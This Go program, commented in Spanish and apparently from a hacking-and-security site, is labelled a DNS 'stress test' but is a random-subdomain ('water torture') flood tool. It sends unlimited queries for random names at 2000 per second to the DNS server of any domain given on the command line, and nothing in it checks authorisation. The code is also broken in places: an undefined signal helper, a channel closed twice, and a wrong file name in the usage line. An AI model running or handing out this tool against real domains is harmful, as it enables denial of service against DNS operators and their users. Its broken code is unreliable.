// Prueba de estrés sobre el DNS autoritativo de dominio
// go run watertorture.com dominio.com
// Monitor en otra consola en paralelo:
// sudo tcpdump -i any -nn -l 'udp port 53' | grep --line-buffered 'hackingyseguridad.com'
// (R) hackingyseguridad.com 2026

package main

import (
	"context"
	"fmt"
	"math/rand"
	"net"
	"os"
	"sync"
	"sync/atomic"
	"time"
)

const (
	// Número de consultas concurrentes
	concurrency = 5000

	// QPS objetivo (peticiones por segundo)
	targetQPS = 2000

	// Tiempo de espera por consulta
	queryTimeout = 2 * time.Second
)

// Generar una cadena aleatoria de subdominio (letras minúsculas + números)
func randomSubdomain(length int) string {
	const charset = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, length)
	for i := range b {
		b[i] = charset[rand.Intn(len(charset))]
	}
	return string(b)
}

func main() {
	if len(os.Args) < 2 {
		fmt.Fprintf(os.Stderr, "Uso: %s <dominio.com>\n", os.Args[0])
		os.Exit(1)
	}
	domain := os.Args[1]

	// Resolver el autoritativo del dominio (NS) o usar el propio dominio
	// Aquí consultamos directamente al dominio indicado (asume que es el autoritativo)
	server := domain
	if len(os.Args) >= 3 {
		server = os.Args[2]
	}
	if _, _, err := net.SplitHostPort(server); err != nil {
		server = net.JoinHostPort(server, "53")
	}

	fmt.Printf("Objetivo: %s (servidor DNS: %s)\n", domain, server)
	fmt.Printf("QPS objetivo: %d | Concurrencia: %d | Consultas: INFINITAS\n", targetQPS, concurrency)
	fmt.Println("Ctrl+C para detener...")

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	// Rate limiter: ticker a 2000 QPS (1 tick cada 500µs)
	interval := time.Second / time.Duration(targetQPS)
	ticker := time.NewTicker(interval)
	defer ticker.Stop()

	var (
		sent     uint64
		errors   uint64
		wg       sync.WaitGroup
	)

	// Canal de trabajos para limitar la concurrencia
	jobs := make(chan struct{}, concurrency)

	// Lanzar workers
	for i := 0; i < concurrency; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for {
				select {
				case <-ctx.Done():
					return
				case _, ok := <-jobs:
					if !ok {
						return
					}
					sub := randomSubdomain(12)
					fqdn := sub + "." + domain
					sendQuery(fqdn, server)
				}
			}
		}()
	}

	// Productor: genera peticiones a 2000 QPS
	go func() {
		for {
			select {
			case <-ctx.Done():
				close(jobs)
				return
			case <-ticker.C:
				select {
				case jobs <- struct{}{}:
					atomic.AddUint64(&sent, 1)
				default:
					// Cola llena: descartamos para mantener el ritmo
					atomic.AddUint64(&errors, 1)
				}
			}
		}
	}()

	// Monitor de estadísticas
	go func() {
		t := time.NewTicker(1 * time.Second)
		defer t.Stop()
		var lastSent uint64
		for {
			select {
			case <-ctx.Done():
				return
			case <-t.C:
				s := atomic.LoadUint64(&sent)
				e := atomic.LoadUint64(&errors)
				fmt.Printf("[%s] Enviadas: %d (QPS: %d) | Errores: %d\n",
					time.Now().Format("15:04:05"), s, s-lastSent, e)
				lastSent = s
			}
		}
	}()

	// Esperar Ctrl+C
	<-interruptChan()
	cancel()
	close(jobs)
	wg.Wait()
}

// Envía una consulta DNS UDP y espera respuesta (o timeout)
func sendQuery(fqdn, server string) {
	conn, err := net.DialTimeout("udp", server, queryTimeout)
	if err != nil {
		return
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(queryTimeout))

	// Construir paquete DNS mínimo (query A, recursion desired)
	msg := buildDNSQuery(fqdn)
	if _, err := conn.Write(msg); err != nil {
		return
	}
	// Leer respuesta (no nos importa el contenido)
	buf := make([]byte, 512)
	conn.Read(buf)
}

// Construye una consulta DNS A para el nombre dado
func buildDNSQuery(fqdn string) []byte {
	// ID aleatorio
	id := uint16(rand.Intn(65536))
	// Flags: RD=1 (recursion desired)
	flags := uint16(0x0100)
	// QDCOUNT=1
	qdcount := uint16(1)

	msg := make([]byte, 0, 12+len(fqdn)+6)
	msg = append(msg, byte(id>>8), byte(id))
	msg = append(msg, byte(flags>>8), byte(flags))
	msg = append(msg, byte(qdcount>>8), byte(qdcount))
	// ANCOUNT, NSCOUNT, ARCOUNT = 0
	msg = append(msg, 0, 0, 0, 0, 0, 0)

	// QNAME: etiquetas
	start := 0
	for i := 0; i <= len(fqdn); i++ {
		if i == len(fqdn) || fqdn[i] == '.' {
			label := fqdn[start:i]
			msg = append(msg, byte(len(label)))
			msg = append(msg, []byte(label)...)
			start = i + 1
		}
	}
	msg = append(msg, 0) // raíz

	// QTYPE=A (1), QCLASS=IN (1)
	msg = append(msg, 0, 1, 0, 1)
	return msg
}

// Manejo simple de SIGINT/SIGTERM
func interruptChan() <-chan os.Signal {
	ch := make(chan os.Signal, 1)
	signalNotify(ch)
	return ch
}
